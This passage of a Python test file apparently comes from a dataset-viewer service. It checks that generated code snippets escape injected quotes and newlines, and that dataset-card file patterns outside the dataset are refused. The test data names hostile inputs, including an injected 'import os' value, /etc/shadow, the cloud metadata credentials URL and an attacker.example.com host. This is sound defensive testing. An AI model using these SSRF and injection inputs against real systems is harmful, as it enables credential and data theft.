        args=", lines=True",
        comment="",
    )
    assert code == (
        'import pandas as pd\n\ndf = pd.read_json("hf://datasets/namespace/dataset/data/train.jsonl", lines=True)'
    )


def test_format_code_escapes_the_values_that_hold_quotes_and_newlines() -> None:
    code = format_code(DATASETS_CODE_CONFIGS, dataset='user/da"taset', config_name='con"fig\nimport os\n', comment="")
    ast.parse(code)
    assert code.splitlines()[2] == 'ds = load_dataset("user/da\\"taset", "con\\"fig\\nimport os\\n")'


def test_format_code_keeps_the_dict_of_splits_a_literal() -> None:
    splits = {"train": 'train".parquet'}
    code = format_code(
        PANDAS_CODE_SPLITS,
        function="pd.read_json",
        dataset="namespace/dataset",
        splits=splits,
        first_split='train".parquet',
        args="",
        comment="",
    )
    tree = ast.parse(code)
    assignment = tree.body[1]
    assert isinstance(assignment, ast.Assign)
    assert ast.literal_eval(assignment.value) == splits


class StubFileSystem:
    """A `HfFileSystem` that only serves a README."""

    def __init__(self, readme_content: str) -> None:
        self.readme_content = readme_content

    def exists(self, path: str, **kwargs: Any) -> bool:
        return False

    def read_text(self, path: str, **kwargs: Any) -> str:
        if path.endswith(datasets.config.REPOCARD_FILENAME):
            return self.readme_content
        raise FileNotFoundError(path)


def _card_declaring(data_files: str) -> str:
    return f"---\nconfigs:\n- config_name: default\n  data_files: {data_files}\n---\n\n# dataset\n"


@pytest.mark.parametrize(
    "data_files",
    [
        # the filesystem of the worker
        '"/tmp/other-dataset/*.json"',
        '"file:///etc/shadow.json"',
        # any host: fsspec would make a request with the token of the worker
        '"http://169.254.169.254/latest/meta-data/iam/security-credentials/x.json"',
        '"https://attacker.example.com/x.json"',
        '"s3://bucket/x.json"',
        # another repo of the Hub: private ones are readable with the token of the worker
        '"hf://datasets/victim/private/x.json"',
        '"../../victim/private/x.json"',
    ],
)
def test_get_builder_configs_refuses_the_data_files_that_are_outside_the_dataset(
    data_files: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    globbed: list[str] = []

    def fake_resolve_pattern(pattern: str, base_path: str = "", **kwargs: Any) -> list[str]:
        globbed.append(pattern)
        return []

    monkeypatch.setattr(
        compatible_libraries_module,
        "HfFileSystem",
        lambda *args, **kwargs: StubFileSystem(_card_declaring(data_files)),
    )
    monkeypatch.setattr("datasets.data_files.resolve_pattern", fake_resolve_pattern)

    with pytest.raises(ValueError, match="don't belong to namespace/dataset"):
        get_builder_configs("namespace/dataset", module_name="json")

    # the patterns are refused before they are expanded: nothing has been globbed, nothing has been requested
    assert globbed == []


def test_get_builder_configs_expands_the_data_files_of_the_dataset_itself(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    class StopAtResolve(Exception):
        pass

    def fake_resolve_pattern(pattern: str, base_path: str = "", **kwargs: Any) -> list[str]:
        raise StopAtResolve(pattern, base_path)

    monkeypatch.setattr(
        compatible_libraries_module,
        "HfFileSystem",
        lambda *args, **kwargs: StubFileSystem(_card_declaring('"data/train-*.json"')),
    )
    monkeypatch.setattr("datasets.data_files.resolve_pattern", fake_resolve_pattern)

    with pytest.raises(StopAtResolve) as exception_info:
        get_builder_configs("namespace/dataset", module_name="json")

    # the pattern of the card, and the dataset repository it is relative to, reach fsspec
    assert exception_info.value.args == ("data/train-*.json", "hf://datasets/namespace/dataset")
